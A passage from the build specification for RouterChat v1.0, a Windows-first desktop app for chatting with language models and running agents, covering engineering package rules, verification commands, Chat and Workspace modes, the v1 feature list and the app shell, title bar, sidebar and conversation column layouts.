# RouterChat v1.0 Build Specification

Status: **normative**. This document is the single source of truth for the v1.0 build.
Date: 2026-12-06. Revision 2 (after the ownership, UX and completeness reviews; every accepted finding is folded in place, rejected or partially accepted ones are explained in §9). Baseline: v0.3.0 (`src/App.tsx` monolith, single IndexedDB key, OpenRouter only).

Inputs merged here: `docs/design/ux-audit.md`, `feature-gap.md`, `performance.md`, `providers.md`, `remote-control.md`.
Where this spec says "per <doc> §N", that section is **incorporated by reference** and is normative unless this spec overrides it. Where this spec and a design doc disagree, **this spec wins**.

Contents
- §0 How to use this spec (rules for all engineers)
- §1 Product overview (modes, feature list)
- §2 UI and information architecture (screens, wireframes, palette, shortcuts, settings, onboarding, tokens, conventions)
- §3 Architecture (layout, state, storage, engine, providers, Rust, commands, events, security, performance)
- §4 Shared contracts (exact TypeScript and Rust types, store API, engine API, provider interface, UI primitive props, registries)
- §5 Work packages (strictly disjoint ownership, waves, briefs, acceptance)
- §6 Manifests (verbatim Cargo.toml, package.json, configs)
- §7 Global testing and release checklist
- §8 Risks and decisions log
- §9 Open questions and review decisions (what was rejected or changed from the reviews, and why)

---

## 0. How to use this spec

### 0.1 Rules for every package

1. **Ownership is exclusive.** A package creates or edits only the files listed in its `owns`. Everything else is read-only to it. The single exception is the integration package **P99**, which may make minimal edits anywhere to wire things together and must list every such edit in its hand-off notes.
2. **Legacy files are read-only until P99.** `src/App.tsx`, `src/main.tsx`, `src/types.ts`, `src/store.ts`, `src/api.ts`, `src/agent.ts`, `src/mcp.ts`, `src/computer.ts`, `src/params.ts`, `src/utils.ts`, `src/styles.css`, `src/hljs.css`, `src/components/**` keep compiling unchanged through waves 1–2 so the old app still runs. New code lives in new folders and **ports** logic from these files (copy, then improve). P99 deletes the legacy files.
3. **Frozen contracts.** `src/core/types.ts`, `src/state/createStore.ts`, `src/core/engine.ts` and `src/providers/types.ts` are written verbatim from §4 by P00. Nobody edits them afterwards except P99. If a package needs an extra type, it declares it in its own files. If a contract is genuinely wrong, the package works around it locally and records the problem in its hand-off notes for P99.
4. **No cross-imports between wave-2 packages** except where a brief says so. Wave-2 packages talk through: the stores (P01), the engine interface (`engine()` from `src/core/engine.ts`), and the registries and slots (P02: commands, keymap, panes, settings sections, slots, layers, toasts). This is what lets them build in parallel.
5. **Rust modules added in v1 must be self-contained module trees** (`src-tauri/src/<name>/mod.rs` + children) that never use `crate::` paths. They are compiled during waves 1–2 through a harness test file (`src-tauri/tests/<name>_harness.rs` containing `#[path = "../src/<name>/mod.rs"] mod <name>;`) and are wired into `lib.rs` only by P99. Existing modules (`tools.rs`, `procs.rs`, …) are already declared and can be edited in place by their owner.
6. **Style:** TypeScript strict, no `any` in exported signatures, functional React components, no UI library, no CSS-in-JS. Each package ships its own CSS file(s) next to its components and uses only the design tokens in §2.20 (no raw hex colours, no raw px font sizes). Class names are prefixed per package (§2.21).
7. **Windows first.** Paths use backslashes in display, are passed to Rust unchanged, and are compared case-insensitively. Shortcuts show `Ctrl`, never `⌘`.
8. **No git commits** are made by any package.
9. **Dependencies are frozen after P00.** Only P00 runs `npm install` / `cargo add` / `cargo generate-lockfile`; nobody else runs `npm install <pkg>`, `npm update`, `cargo update` or `cargo add`, and nobody edits `package.json`, `package-lock.json`, `Cargo.toml` or `Cargo.lock`. A package that needs a new dependency works around it (small local helper) and lists the request in its hand-off; P99 decides and adds it. (`npm ci`/`npm install` without arguments, which only reproduce the lockfile, are fine.)
10. **React in non-UI code.** "Non-UI" modules (`src/engine/**`, `src/providers/**` except `hooks.ts`, `src/storage/**`, `src/search/**`, pure `src/core/*.ts`) contain no JSX, no components and no hooks. A *transitive* import of `react` through `src/state/createStore.ts` is allowed. Hooks live in dedicated files: `src/state/hooks.ts` (all P01 hooks, incl. `useLiveMessage`, `useBlobUrl`), `src/providers/hooks.ts` (P03), `src/ui/registry/*` (P02). Engine code registers commands with the plain `registerCommand()` function, never a hook.
11. **Error isolation.** Every package wraps each region it renders (message row, inspector pane, settings section, overlay, page) in P02's `ErrorBoundary` (§4.5) so one crash (Mermaid, xterm, a settings section) never takes down the app.
12. **Lazy by default.** The following are always `React.lazy`/dynamic `import()` and never reachable from the entry chunk's static imports: Settings page, Onboarding, Library page, full model picker, Tune pane, Info pane, all Workspace panes, Artifacts pane, remote UI (PairDialog, RemotePanel), Agents sheet, ShortcutsSheet, Mermaid, KaTeX, xterm, sucrase, lowlight grammars, `react-dom/server`, the HTML exporter. Every package states the raw/gzip size of its entry-reachable code in its hand-off (`npx vite build` + `npm run check:bundle` output).

### 0.2 Verification commands (used in every acceptance list)

| Check | Command (run from repo root) |
|---|---|
| Typecheck (app code) | `npx tsc --noEmit -p tsconfig.json` and filter output to your owned paths: zero errors in your files. Errors in files you don't own are not yours to fix. |
| Typecheck (tests) | `npx tsc --noEmit -p tsconfig.test.json`, filtered to your owned test files. |
| Unit tests (TS) | `npx vitest run <your test folder>` |
| Rust, P04 | `cargo test --manifest-path src-tauri/Cargo.toml --test net_harness` and `cargo test --manifest-path src-tauri/Cargo.toml --lib mcp::` |
| Rust, P05 | `cargo test --manifest-path src-tauri/Cargo.toml --lib` and `cargo test --manifest-path src-tauri/Cargo.toml --test workspace_harness` |
| Rust, P06 | `cargo test --manifest-path src-tauri/Cargo.toml --test remote_harness` and `cargo build --manifest-path src-tauri/Cargo.toml --example remote_mock` |
| Rust, P07 | `cargo test --manifest-path src-tauri/Cargo.toml --test desktop_harness` |
| Rust, everything (P00 and P99 only) | `cargo check --manifest-path src-tauri/Cargo.toml --all-targets` and `cargo test --manifest-path src-tauri/Cargo.toml --all-targets` |
| Full app (P99 only) | `npm run build` then `npm run tauri build -- --debug` |
| Bundle budget (P00 baseline, P99 gate) | `npm run check:bundle` |

**Toolchain.** The only installed toolchain is `stable-x86_64-pc-windows-msvc` = rustc **1.92.0**. All commands use plain `cargo` (never `cargo +1.92`, which would download a second toolchain). P00 records `rustc -V` in its hand-off; nobody runs `rustup update` during the build. `rust-version = "1.92"` in Cargo.toml plus `resolver = "3"` keep dependency resolution MSRV-aware.

**Per-package Rust gates.** Rust packages in wave 1 share one crate. A package's gate is only its own harness / lib filter above (a harness compiles only the module it `#[path]`-includes plus the lib); a package is never blocked by another package's in-progress harness or example. The lib itself is shared by P04 (`mcp.rs`) and P05 (`tools.rs`, `procs.rs`, `docs.rs`, `computer.rs`, `tests.rs`): both keep the lib compiling at every point they hand control back (work in compiling increments; stub with `todo!()` behind a compiling signature rather than leave it broken). If the lib is broken by the other package, run your harness test anyway (harnesses don't depend on the lib's other modules) and note it. `--all-targets` is run only by P00 (before anyone starts) and P99.

Set `CARGO_TARGET_DIR=src-tauri/target` (default) so all Rust packages share one build cache.

---

## 1. Product overview

### 1.1 Positioning

RouterChat is a Windows-first desktop app for chatting with and running agents on **any model**: OpenRouter's 300+ models, direct vendor APIs (OpenAI, Anthropic, Google, xAI, Groq, DeepSeek, Mistral, Together, Fireworks, Cerebras), local servers (Ollama, LM Studio) and any OpenAI- or Anthropic-compatible endpoint. It keeps v0.3's strengths (full request-level parameter control, live provider routing and endpoint stats, per-message cost, an agent harness with approvals, diffs and undo, MCP, Windows computer use) and adds what users expect from Claude Desktop, ChatGPT, Cursor and Antigravity: two clear modes, projects, assistants, a prompt library, artifacts, message versions, a command palette, a calm visual design, fast long chats, notifications, a tray with quick-ask, and **remote control from a phone**.

Design principle: **quiet chrome, loud content.** Power features are one click away but never in the way.

### 1.2 Chat mode vs Workspace mode

Every conversation has exactly one `mode`, chosen at creation and shown at all times.

| | **Chat** | **Workspace** |
|---|---|---|
| Mental model | claude.ai / ChatGPT: talk to a model | Claude Code / Cursor / Antigravity: an agent working in a folder |
| Bound to | nothing; optionally a **Project** (shared instructions + knowledge files) | a folder on disk (`conversation.workspace`) |
| Tools | **none by default**. Added per chat from the composer **+ menu**: Web search, Connectors (MCP servers, pick which), Use my computer | Local file/command tools always on. Connectors per workspace default (Settings ▸ Connectors). Computer use from the + menu |
| Permission chip | shown only when an acting tool is on (Connectors or Computer) | always shown: **Plan · Read only · Ask first · Auto-edit · Full access** |
| Right inspector tabs | Tune · Info · Artifacts | Files · Changes · Plan · Terminal · Tune (+ Artifacts, Info in the "⋯ more" overflow when narrow) |
| Sidebar list | Projects (collapsible) then Pinned / Today / Yesterday / Previous 7 days / Older | one collapsible group per workspace folder (name, git branch), sessions inside, status glyphs |
| Empty state | greeting, centered composer, 4 suggestion chips, favorite models row, assistant picker | folder card (path, branch, dirty count, AGENTS.md status, permission explainer), task chips |
| Default model | `settings.defaultModels.chat` | workspace override, else `settings.defaultModels.workspace` |

**Switching and creating**
- The sidebar has a segmented switch **[ Chat | Workspace ]** (`uiStore.view`). It filters the sidebar list and decides what **New** creates. It never changes an existing conversation's mode. Each half carries a count badge of conversations in that mode that **need you** (pending approval or plan decision), e.g. `Workspace ◆2`, so filtered-out agents are never invisible.
- **Switching the view switches the main column too** (`setView`, §4.2): the main column opens `uiStore.lastActive[view]` if it still exists and isn't archived, else the most recently updated conversation of that mode, else that mode's empty state (Chat: a fresh empty chat via `newConversation({mode:"chat"}, {activate:true, reuseEmpty:true})`; Workspace with no folders: the Workspace first-use state, §2.15). The inspector shows that mode's remembered open state and tab. A Chat conversation is therefore never shown next to the Workspace list or vice versa.
- Opening a conversation (sidebar, palette, notification, remote, Agents sheet) switches the view to that conversation's mode automatically.
- **Ctrl+N** creates a new item in the current view: a chat (Chat view), or a new session in the current workspace (Workspace view; current workspace = workspace of the active conversation, else the most recently used workspace, else the Open-folder dialog). It **reuses** the active conversation instead of creating another if that one is empty (`messageCount === 0`), of the same mode, same workspace, not incognito (`reuseEmpty: true`, §4.2). **Ctrl+Shift+N** always creates a plain chat (also reusing an empty plain chat). **Ctrl+O** opens a folder and starts a session in it (never reuses). Incognito is in the New split-button menu and the palette ("New incognito chat").
- New conversations **never inherit** another conversation's folder, tools or permission mode (fixes ux-audit #2). They take defaults from settings, the workspace's settings, the project and the assistant, in that order of increasing priority.
- Conversion is explicit, from the chat's `⋯` menu: **Move to workspace…** (pick a folder; mode becomes `workspace`) and **Detach from folder** (mode becomes `chat`; tools reset to chat defaults; a system notice row is added to the transcript).
- MCP servers no longer turn every chat into an agent chat (fixes ux-audit #1). In Chat mode the harness is active only when `tools.connectors` resolves to ≥ 1 **configured and enabled** server or `tools.computer` is true (§3.4 rule 5; connection state does not decide it).
- **Folder missing.** If a workspace folder can't be found (deleted, renamed, OneDrive offline, drive unplugged; checked with `paths_exist` on open, on window focus and before each turn), the folder card, the workspace group header and the attention bar show "Folder not found · Locate… · Detach to chat · Remove from list". Local tools are disabled (sending is blocked with that card) until resolved. *Locate…* picks a folder and rewrites `conversation.workspace` for every conversation of that workspace and the `WorkspaceInfo` entry.
- **Model fit.** In Workspace mode (or Chat with an acting tool) a model without `caps.tools` gets a warning badge on the model chip and a composer hint "This model can't use tools · Switch to {suggested}" (unknown caps = no warning). An attached image on a model without image input gets "This model can't see images · Switch…". The popover flags such models with a muted "no tools"/"no vision" tag instead of hiding them.

**Migration of v0.3 data:** conversations with `workspace` → `mode: "workspace"`. Others → `mode: "chat"` with `tools.connectors = "all"` if MCP servers were configured and `mcpOff` was not set (preserves behaviour), else `[]`. `computerUse` → `tools.computer`. `params.enabled["plugin.web"]` → `tools.web`. A one-time "What's new" card explains modes and lists where moved features now live (§3.3 "What's new" content).

### 1.3 v1 feature list

Legend: **M** = must ship in v1. **S** = should ship in this pass (owner builds it after its M items; may slip to v1.1). Package ids refer to §5.

**Foundations**
| # | Feature | Pri | Pkg |
|---|---|---|---|
| F1 | External store with selectors; App.tsx under 200 lines | M | P01, P99 |
| F2 | IndexedDB v2 storage: per-message rows, content-addressed blobs, dirty-write queue, safe migration from v0.3 | M | P01 |
| F3 | Message tree with versions (`< 2/3 >`), regenerate/edit keep old versions | M | P01, P08, P10 |
| F4 | Full-text search over all messages (worker), title search instant | M | P01, P09 |
| F5 | Turn engine extracted from React behind `EngineApi` + events | M | P08 |
| F6 | All model HTTP through Rust (`net_stream`), keys in Windows Credential Manager | M | P03, P04 |
| F7 | Command, keymap, pane and settings-section registries | M | P02 |
| F8 | Design tokens, light/dark/system themes, accents, density, reduced motion | M | P02 |
| F9 | Real CSP; artifacts isolated on their own origin | M | P99, P07 |

**Chat experience**
| # | Feature | Pri | Pkg |
|---|---|---|---|
| C1 | Chat / Workspace modes as in §1.2 | M | P09, P11, P08 |
| C2 | Composer: + menu, ≤4 chips, active-tool tokens, @mentions, slash menu, drafts per chat, drop overlay, paste images | M | P11 |
| C3 | Model chip popover (favorites, recent, search) + full model picker with facets, family rows and "via" provider chips | M | P11 |
| C4 | Virtualized message list, block-memoized streaming Markdown, lazy KaTeX/highlight, only newest message animates | M | P10 |
| C5 | Turn grouping "Worked for 1m 12s · 9 steps", one-line tool rows, unified tool-call look | M | P10 |
| C6 | Message actions: Copy · Regenerate · Edit · ⋯ (Branch, Raw, Logprobs, Read aloud, Delete with undo) | M | P10 |
| C7 | Code block actions: copy, save as file, apply to workspace file (diff preview), insert into composer, run in terminal, open as artifact, wrap, collapse >40 lines | M | P10 |
| C8 | Mermaid diagrams (lazy) | M | P10 |
| C9 | Artifacts pane: HTML, SVG, Mermaid, Markdown, code; versions; sandboxed on `rcart://` origin; save/copy/open externally | M | P10, P07 |
| C10 | React artifacts (sucrase + local React UMD) | S | P10 |
| C11 | Multi-model compare (2–4 models, columns, "continue with this") | **Later** (no owner in this pass; `compareGroup` stays reserved in `ChatMessage`) | — |
| C12 | Read aloud (speechSynthesis) | S | P10 |
| C13 | Voice dictation (MediaRecorder → transcription-capable provider via `net_fetch` binary body) | S | P11 |
| C14 | Image mode: + menu toggle (image-output models only) sets `modalities:["image","text"]` and shows aspect/size chips (P11); generated images render inline with lightbox and Save (P10). Per-chat gallery is Later | S | P11, P10 |
| C15 | Export: Markdown, JSON, self-contained HTML; Print to PDF | M (MD/JSON/HTML), S (PDF) | P01, P09 |
| C16 | In-chat find (Ctrl+F) over the loaded path, with match count, next/previous and highlight (the list is virtualized, so browser find can't work) | M | P10 |
| C17 | Queue while running: Enter queues a follow-up ("Queued · sends after this turn · ✕"); Ctrl+Enter stops and sends now | M | P08, P11 |

**Organisation and knowledge**
| # | Feature | Pri | Pkg |
|---|---|---|---|
| O1 | Projects (Chat mode): instructions, knowledge files (whole-file injection when it fits, BM25 chunks otherwise), default model/assistant | M | P14, P01, P08 |
| O2 | Assistants (replace Presets): name, emoji, model, instructions, params, tools, starters; 8 built-ins; import/export JSON | M | P14 |
| O3 | Prompt library with `{{var}}`, `{{var:default}}`, `{{var|a|b}}`, `{{clipboard}}`, `{{date}}`, `{{selection}}`; insert from `/` and palette; Tab-through fill form | M | P14, P01, P11 |
| O4 | Pin, archive, tags (chat ⋯ ▸ Tags… editor, chips in the row tooltip and title bar, sidebar tag filter, palette `tag:` filter), multi-select bulk (archive, delete, move to project), drag to project | M | P09 |
| O5 | Memory: user-visible facts (global and per project), model tools `memory_add/update/delete` (approval per mode), editor | S | P14, P08 |
| O5b | Incognito chats: New ▾ ▸ "New incognito chat" and palette; persistent "Incognito · not saved" badge in the title bar; nothing persisted (no rows, blobs memory-only, no debug records, no memory tools); usage totals still counted (no conversation link) | M | P01, P08, P09 |
| O7 | **Library** page (sidebar footer entry "Library", palette `library.open.*`): Assistants · Prompts · Projects · Memory, each browsable with "New chat with…" / "Insert" actions. Settings keeps only defaults | M | P14, P09 |
| O6 | Usage dashboard: spend by day/model/provider/project, CSV export, budget warn/block, provider balance in sidebar footer | M | P12, P01, P08 |

**Workspace / agent**
| # | Feature | Pri | Pkg |
|---|---|---|---|
| W1 | All v0.3 agent tools, approvals, always-allow, undo, AGENTS.md, compaction, `/init`, `/review`, step limit, PDF paging, Office/Excel extraction, background commands, fetch_url | M | P08, P05 |
| W2 | Plan mode (`AgentMode "plan"`): read-only tools + `propose_plan`; plan shown as an editable card with "Approve & run (Ask / Auto-edit)" and "Revise" | M | P08, P13, P10 |
| W3 | Inspector ▸ Files: tree, preview (text, image, PDF/Word/Excel extracted text), `@` mention, open externally | M | P13, P05 |
| W4 | Inspector ▸ Changes: session changes (per tool edit, +/−, undo file / undo turn / undo all) and git (status, diff, stage, unstage, discard, commit with AI message) | M | P13, P05 |
| W5 | Checkpoints & rewind: "Rewind to here" ▸ Restore code / Restore conversation / Both | M | P08, P10 |
| W6 | Inspector ▸ Terminal: ConPTY terminals (xterm.js), agent background commands as read-only tabs, Stop | M | P13, P05 |
| W7 | Inspector ▸ Plan: todo list (full), plus one-line plan chip in the attention bar | M | P13, P09 |
| W8 | Status per conversation (running, needs you, unread, error), attention bar, notifications, taskbar attention, title-bar "needs you" pill visible on every page | M | P09, P07 |
| W8b | **Agents sheet** (Ctrl+Shift+A, sidebar header icon, palette "Agents"): every running / waiting / paused / errored conversation across workspaces and chats with status, activity line, elapsed time, cost so far, inline Allow / Deny / Stop / Open | M | P09 |
| W8c | Post-turn summary: a turn that edited files ends with "N files changed +a −b · Review · Undo turn" | M | P10 |
| W9 | Subagents (`task` tool, read-only or inherit, depth 1, parallel ≤3) | S | P08 |
| W10 | User slash commands from `.routerchat/commands/*.md` and `%APPDATA%\RouterChat\commands\*.md` | S | P08 |
| W11 | Context breakdown inside the **Info** pane (system prompt parts by source, knowledge, memory, tools, messages with token estimates, Compact now); there is no separate Context pane | S | P15, P08 |
| W12 | Mentions index in Rust (no full walk per keystroke), all blocking Rust work off the main thread, Job-object kill tree | M | P05 |
| W13 | Computer use as before, JPEG screenshots, retention policy, explainer dialog, persistent amber strip | M | P05, P08, P09, P11 |

**Providers**
| # | Feature | Pri | Pkg |
|---|---|---|---|
| R1 | Provider registry, `providerId:modelId` refs, OpenAI-compatible dialect: OpenRouter, OpenAI (chat), Groq, DeepSeek, Mistral, Together, Fireworks, Cerebras, xAI (chat fallback), Google (compat), Ollama, LM Studio, custom | M | P03 |
| R2 | Local server auto-detect (Ollama, LM Studio) with $0 cost and "local" badge | M | P03 |
| R3 | Catalog merge + enrichment from OpenRouter, SWR cache, family grouping | M | P03 |
| R4 | Parameter scope/canonical mapping, "Not sent" chips, OpenRouter-only groups hidden for others | M | P03, P15 |
| R5 | Native Anthropic Messages dialect (thinking + signatures, tool_result images, prompt caching, PDFs) | M | P17 |
| R6 | OpenAI Responses dialect (OpenAI and xAI default) | S | P17 |
| R7 | Native Gemini dialect | S | P17 |
| R8 | Utility model for titles and compaction; estimated cost "~$" when provider gives none | M | P03 |

**Desktop integration**
| # | Feature | Pri | Pkg |
|---|---|---|---|
| D1 | Custom title bar (36 px) with breadcrumb, context ring + cost, `⋯` chat menu, inspector toggle, caption buttons | M | P09, P99 |
| D2 | Windows notifications (approval needed, long run finished) when unfocused; taskbar overlay dot + flash | M | P07 |
| D3 | Tray icon (New chat, Quick ask, Show, Remote on/off, Quit) and close-to-tray | M | P07 |
| D4 | Global quick-ask hotkey opening a small always-on-top window. **Off by default** (`quickAskHotkey: null`); onboarding step 4 and the "What's new" card offer "Enable quick ask with Ctrl+Alt+Space"; any accelerator can be recorded in Settings ▸ General; registration failures are shown ("Shortcut in use by another app") | M | P07, P12 |
| D5 | Single instance, window state restore | M | P07, P99 |
| D6 | Auto-update via GitHub Releases (`tauri-plugin-updater`), banner "Restart to update" | M (code), release keys supplied by the user | P07, P12 |
| D7 | Onboarding (4 steps) and Getting-started checklist | M | P12 |
| D8 | Launch at login (autostart) | S | P07 |

**Remote control**
| # | Feature | Pri | Pkg |
|---|---|---|---|
| X1 | Embedded LAN server (axum + WebSocket), QR/short-code pairing, desktop confirmation, devices, view-only, revoke, audit | M | P06, P16 |
| X2 | Phone web client: chats, conversation with live streaming, approvals inbox + docked approval card, Stop, new chat (Chat/Workspace), model chip, files browser, uploads | M | P06 |
| X3 | Desktop bridge (requests, diffs, delta tap, resume ring), badge, pair dialog, settings section | M | P16 |
| X4 | Keep-awake while remote is on; works minimized and in tray | M | P06, P07 |
| X5 | Off-LAN guidance (Tailscale direct and `tailscale serve`, Cloudflare Tunnel + Access), extra hosts, behind-proxy | M | P06, P16 |
| X6 | Telegram bot remote | Later | — |

**LATER (not in this pass):** git worktrees per session, split view, preview/browser pane with click-to-comment, Gist sharing, MCP OAuth + resources browser, Task-Scheduler runs while closed, scheduled tasks/automations, local whisper, knowledge from URLs/sitemaps, embeddings retrieval, multi-assistant threads, plugin system, sync between machines, Telegram bot, HTTPS-only remote extras (Web Push, PWA install), multi-model compare (C11), per-chat image gallery, deep links (`tauri-plugin-deep-link`), prompts as files in `%APPDATA%` / SKILL.md compatibility, message-search filters (role, model, project, date), project zip export, binary IPC for screenshots, native file/folder drag-drop with paths. Reasons are in §8.

### 1.4 Non-goals for v1

- No hosted server, accounts, or cloud relay.
- No macOS/Linux packaging work (code stays portable where free; `#[cfg(windows)]` guards remain).
- No Rust-side conversation store; the webview stays the source of truth (remote relays through it).

---

## 2. UI and information architecture

This section is normative for layout, behaviour and copy. Visual details not stated here follow ux-audit Part 3.

### 2.1 App shell

```
┌ ◧ RouterChat  Workspace ▸ routerchat (main ±3) ▸ "Fix MCP reconnect" ✎   [📱 1] ◔ 41% · $0.21  ⋯  ◨  ─ □ ✕ ┐  title bar 36px
├───────────────┬──────────────────────────────────────────────────────┬──────────────────────────────────┤
│ [Chat|Work]   │                                                      │ Files Changes Plan Term Tune  ⋯  │
│ + New session▾│            conversation column (max 760px)            │──────────────────────────────────│
│ ⌕ Search  ^K  │                                                      │                                  │
│               │                                                      │      right inspector             │
│ ▾ routerchat  │                                                      │      (320–560 px, resizable)     │
│   ● Fix MCP…  │                                                      │                                  │
│   ◐ Add tests │   ┌ attention bar (approvals, plan chip, warnings) ┐ │                                  │
│ ▸ thesis      │   ├────────────────────────────────────────────────┤ │                                  │
│               │   │ composer                                       │ │                                  │
│───────────────│   │ (+) ⛨ Ask first ▾  ◇ Sonnet 4.5 ▾  ✦ Med ▾  (↑)│ │                                  │
│ ● $12.40 left │   └────────────────────────────────────────────────┘ │                                  │
│ ⚙ Settings    │                                                      │                                  │
└───────────────┴──────────────────────────────────────────────────────┴──────────────────────────────────┘
```

Regions and sizes:
- **Title bar** 36 px, custom (`decorations: false`). The bar is a `data-tauri-drag-region` except for interactive children. Double-click toggles maximize.
- **Sidebar** default 248 px, resizable 200–360, collapsible to 0 (Ctrl+B). Width persisted in `uiStore.sidebar` (and `kv`).
- **Main column**: message list + attention bar + composer. Reading column max 760 px, centered, never narrower than 520 px (panels yield first).
- **Inspector** (right) default 380 px, resizable 320–560; a pane marked `wide` (Artifacts) may be resized up to 60 % of the window and has a Fullscreen toggle (covers the main column; Esc returns). Open state and selected tab are remembered **per mode**. Chat mode: closed by default; opens on **Artifacts** automatically when a turn produces its first artifact (setting `artifactsAutoOpen`, default on). Workspace mode: open by default on **Files**; switches to **Changes** automatically the first time a turn edits a file (once per conversation, from `files:changed` with that `convId`).
- **Breakpoints** (window width): ≥1280 all three docked. 1024–1279: inspector overlays the main column as a sheet with a scrim. <1024: sidebar becomes a 48 px icon rail (New, Search, Mode, Agents, Library, Settings) and the inspector is a full-height overlay.
- **Pages**: Settings, Library and Onboarding replace sidebar + main column (title bar stays). Esc or "← Back" returns. Because the title bar stays, its **needs-you pill** ("◆ 1 chat needs you · Review", amber) keeps approvals reachable from any page; Review opens the conversation (or the Agents sheet when several need you). Runs keep going while a page is open.
- **Error boundaries**: per region (§0.1 rule 11). A failed region shows "Couldn't render this · Show details · Reload pane" in place.

### 2.2 Title bar

Left → right:
1. Sidebar toggle (IconButton `panel-left`, Ctrl+B).
2. App mark + "RouterChat" (hidden < 1024 px).
3. **Breadcrumb**: `Mode ▸ [Project | Workspace (branch ±dirty)] ▸ Title`. Mode is a badge (Chat / Workspace; "Incognito · not saved" badge when incognito). The workspace segment shows folder name and git branch with dirty count from `git_status` (refreshed on window focus and after `files:changed`). The title is click-to-rename inline (Enter saves, Esc cancels). Clicking the project/workspace segment opens its settings sheet. Under the title, a small "✎ Custom instructions" indicator appears when the conversation has its own `systemPrompt` (click → Tune ▸ Instructions). Tags show as small chips after the title (max 2 + "+N").
4. Spacer (drag region).
5. **Needs-you pill** (P09; hidden when nothing needs you outside the current view; on pages it counts everything).
6. Slot `remote-badge` (P16 RemoteBadge: grey "Remote", green "Remote · 2", amber "Pairing 9:41").
7. **Context ring + cost**: ring = `lastContextTokens / contextLength`; text `41% · $0.21`. Amber ≥ 85 %, red ≥ 95 %. Click → **usage popover**: tokens in/out/cached/reasoning, cost ("~" prefix when estimated), context % of model, cost by model in this chat, **Compact now**, "Open Info" (Info pane has the full breakdown).
8. **`⋯` chat menu**: Rename · Edit instructions… · Tags… · Pin/Unpin · Archive · Move to project ▸ · Move to workspace… / Detach from folder · Branch from last message · Export ▸ (Markdown, JSON, HTML, Copy as Markdown, Print…) · Delete (danger, confirm).
9. Inspector toggle (IconButton `panel-right`, Ctrl+Shift+B) with a dot badge when a pane has unseen activity.
10. Caption buttons: minimize, maximize/restore, close (`getCurrentWindow().close()`; Rust decides hide vs quit, §3.12). 46×36 px hit areas; close hover uses `--danger` background.

An **update banner** (not a toast) appears at the top of the sidebar footer when `uiStore.update` is set: "Update 1.0.3 ready · Restart to update · Later" (P09 renders, P07 sets it).

### 2.3 Sidebar

```
[ Chat ◆1 | Workspace ◆2 ]    ⧉      segmented, needs-you count per half; ⧉ = Agents sheet (Ctrl+Shift+A)
[+ New chat           ^N] [▾]        split button; ▾ = New chat in project…, New with assistant…, New incognito chat (Chat view)
                                       or Open folder…, recent folders (Workspace view)
⌕ Search                 ^K   ⫶      opens palette filtered to conversations; ⫶ = filter menu (tags, show archived)
── Chat view ───────────────────────
PROJECTS                         +    collapsible; each project collapsible; ⋯ per project
  ▸ 📘 Thesis              3
PINNED
  Trip plan
TODAY
  Rust lifetimes            ●         status glyph right-aligned
  Regex help                ◐
YESTERDAY / PREVIOUS 7 DAYS / OLDER (by month)
[Show archived]
── Workspace view ──────────────────
▾ routerchat   main ±3   ◆1   ⋯     group per WorkspaceInfo; STABLE order: pinned, then lastUsedAt as of load / last manual refresh
    ◆ Fix MCP reconnect               amber diamond = needs approval
    ◐ Add tests                       spinner = running
    ✓ Refactor
▸ thesis      ⚠ Folder not found
────────────────────────────────────
[Update 1.0.3 ready · Restart]        update banner (only when available)
GETTING STARTED (first week)  2/5 ✕
● OpenRouter $12.40 · 2 providers     account chip → Settings ▸ Usage ("Offline · using cached models" in grey when offline)
▦ Library                             Library page (assistants, prompts, projects, memory)
⚙ Settings                    ^,
```

Rows are `--h-md`, one-line title, with a right-aligned **status glyph**; shapes differ, not only colours: `◐` running (spinner), `◆` amber needs you (approval or plan decision; pulse unless reduced motion), `●` blue finished-unread, `!` red error. No model avatar. Hover shows `⋯` (same menu as the title-bar chat menu); right-click opens it. Tooltip: model, mode, updated time, cost, tags.

**Ordering is stable.** Workspace groups and rows never move under the cursor while the sidebar is hovered or focused. Order is recomputed on: app start, view switch, creating/opening a conversation, and window focus. Needs-you is shown as a group badge (`◆1`), not by re-sorting. Date groups (Chat view) recompute on the same triggers.

**Empty states.** Chat view with no chats: "No chats yet · Start a chat (Ctrl+N)". Workspace view with no folders: "Open a folder to let an agent work in it · [Open folder…] · Recent folders" (recent = `settings.workspaces`, which survive removing all sessions); the main column shows the same card (§2.15). Projects header with no projects: "Group chats and files · New project". Archived list empty: "Nothing archived".

Interactions: click opens. Ctrl/Shift-click multi-selects, showing a bulk bar at the top ("3 selected · Archive · Move to project ▸ · Delete · ✕"). Drag a chat onto a project. F2 renames. Delete key deletes selected (confirm). Lists over 150 rows are virtualized (fixed row height, group headers count as rows).

Workspace group `⋯`: New session · Open in Explorer · Workspace settings… (sheet: display name, instructions (merged after AGENTS.md), default model, default permission, connectors) · Locate… (only when missing) · Remove from list.

**Agents sheet** (P09, right `Sheet`, Ctrl+Shift+A / ⧉ / palette "Agents"): one row per conversation with a `RunState` or a pending approval/plan, across both modes, grouped "Needs you" · "Running" · "Paused / error". Row: status glyph, title, workspace or project, activity line (`RunState.activity`), elapsed (live), cost so far this turn, and inline actions: Allow / Deny (first pending approval; "Review" when it has a diff), Stop, Continue (paused), Open. Empty: "No agents running. Start one from a workspace (Ctrl+O)." The phone client's main screen uses the same grouping.

### 2.4 Conversation column

- **User messages**: right-aligned bubble (`--user-bubble`, `--r-xl`), attachments as thumbnails/chips above the text, "from Pixel 8" label when `via` is set. Hover actions under the bubble: **Copy · Edit · ⋯** (⋯: Branch to new chat, Rewind to here ▸, Delete). **Edit** turns the bubble into an inline editor (same width, autosized) with **Save & resend** (Ctrl+Enter; `engine().editMessage(…, true)`, creates a sibling version) and **Cancel** (Esc); "Save without resending" is in Developer mode only.
- **Assistant messages**: full width, no header. Footer (on hover; always on the last message): `model · tokens · $cost · tok/s` and actions **Copy · Regenerate · ⋯** (⋯: Edit text (Developer mode; patches in place), Branch to new chat, Rewind to here ▸ (Restore code / Restore conversation / Both), View raw request/response, Show token probabilities (if logprobs), Read aloud (S), Delete). Delete shows an Undo toast instead of a confirm.
- **Before the first token**: every pending assistant message shows "Waiting for {provider label}… 4s" (live seconds), the provider status line when one arrives (`LiveMessage.status`, e.g. "Rate limited · retrying in 12s"), and the composer shows Stop. Reasoning models switch to the "Thinking…" shimmer once reasoning deltas arrive.
- **Version pager** `‹ 2/3 ›` appears on any message whose parent has more than one child. Alt+← / Alt+→ change version for the last such message on the path (or the focused one).
- **Reasoning**: collapsed "Thought for 6s ▸" disclosure; shimmer "Thinking…" while streaming.
